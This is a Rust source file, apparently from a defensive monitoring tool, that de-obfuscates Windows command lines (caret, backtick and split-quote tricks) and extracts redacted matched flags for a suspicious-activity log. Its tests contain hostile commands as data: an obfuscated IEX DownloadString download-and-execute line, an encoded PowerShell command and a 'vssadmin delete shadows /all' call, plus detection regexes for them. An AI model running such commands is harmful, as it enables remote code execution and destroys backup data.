use regex::Regex;

use crate::Privacy;

/// Normalizes common command-line obfuscation tricks before rule matching:
/// - Strips `cmd.exe` caret escapes (`p^o^w^e^r^s^h^e^l^l` -> `powershell`)
/// - Strips PowerShell backtick escapes inside tokens (``I`E`X`` -> `IEX`)
/// - Unwraps split-quote fragments inside single tokens (`v"ss"admin` -> `vssadmin`)
/// - Collapses repeated ASCII whitespace into single spaces.
pub fn canonicalize_command_line(raw: &str) -> String {
    let mut cleaned = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch == '^' {
            if let Some(&next) = chars.peek()
                && !next.is_whitespace()
            {
                cleaned.push(next);
                chars.next();
                continue;
            }
            cleaned.push(ch);
            continue;
        }
        if ch == '`' {
            if let Some(&next) = chars.peek()
                && matches!(next, 'a'..='z' | 'A'..='Z' | '0'..='9' | '-' | '_')
            {
                cleaned.push(next);
                chars.next();
                continue;
            }
            cleaned.push(ch);
            continue;
        }
        cleaned.push(ch);
    }

    // Remove quotes that split an identifier without whitespace inside (e.g. `v"ss"admin`).
    let unsplit = strip_inline_split_quotes(&cleaned);

    let mut collapsed = String::with_capacity(unsplit.len());
    let mut prev_space = true;
    for ch in unsplit.chars() {
        if ch.is_whitespace() {
            if !prev_space {
                collapsed.push(' ');
                prev_space = true;
            }
        } else {
            collapsed.push(ch);
            prev_space = false;
        }
    }
    collapsed.trim().to_owned()
}

fn strip_inline_split_quotes(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'"' {
            // Check if closing quote appears soon with no whitespace inside and adjacent to word chars.
            let prev_word = i > 0 && is_token_char(bytes[i - 1]);
            if let Some(rel_end) = text[i + 1..].find('"') {
                let inner = &text[i + 1..i + 1 + rel_end];
                let after_idx = i + 1 + rel_end + 1;
                let next_word = after_idx < bytes.len() && is_token_char(bytes[after_idx]);
                if (prev_word || next_word)
                    && !inner.bytes().any(|b| b.is_ascii_whitespace())
                    && inner.len() <= 32
                {
                    out.push_str(inner);
                    i = after_idx;
                    continue;
                }
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn is_token_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'/' | b'\\')
}

/// Extracts short, privacy-redacted matched flag tokens for safe inclusion in `Suspicious.log`.
pub fn extract_matched_flags(canonical: &str, patterns: &[Regex]) -> Vec<String> {
    let mut flags = Vec::new();
    for regex in patterns {
        for m in regex.find_iter(canonical) {
            let snippet = m.as_str().trim();
            if snippet.is_empty() {
                continue;
            }
            let (safe, _) = Privacy::redact(snippet);
            let truncated: String = safe.chars().take(48).collect();
            if !flags
                .iter()
                .any(|existing: &String| existing.eq_ignore_ascii_case(&truncated))
            {
                flags.push(truncated);
                if flags.len() >= 6 {
                    return flags;
                }
            }
        }
    }
    flags
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn removes_cmd_caret_and_powershell_backtick_obfuscation() {
        assert_eq!(
            canonicalize_command_line(r"p^o^w^e^r^s^h^e^l^l -e`c   SQBFAFgA"),
            "powershell -ec SQBFAFgA"
        );
        assert_eq!(
            canonicalize_command_line(r#"v"ss"admin   delete   shadows /all"#),
            "vssadmin delete shadows /all"
        );
        assert_eq!(
            canonicalize_command_line(
                r#"I`E`X (New-Object Net.WebClient).Down`load`String('http://x')"#
            ),
            "IEX (New-Object Net.WebClient).DownloadString('http://x')"
        );
    }

    #[test]
    fn preserves_normal_quoted_paths_with_spaces() {
        let cmd = r#""C:\Program Files\App\tool.exe" --mode normal"#;
        assert_eq!(canonicalize_command_line(cmd), cmd);
    }

    #[test]
    fn extracts_deduped_redacted_flags() {
        let re = vec![
            Regex::new(r"(?i)(?:^|\s)-(?:e|ec|en|enc|encodedcommand)(?:\s|$)").unwrap(),
            Regex::new(r"(?i)downloadstring").unwrap(),
        ];
        let flags = extract_matched_flags("powershell -ec AAAA downloadstring", &re);
        assert_eq!(flags, vec!["-ec", "downloadstring"]);
    }
}
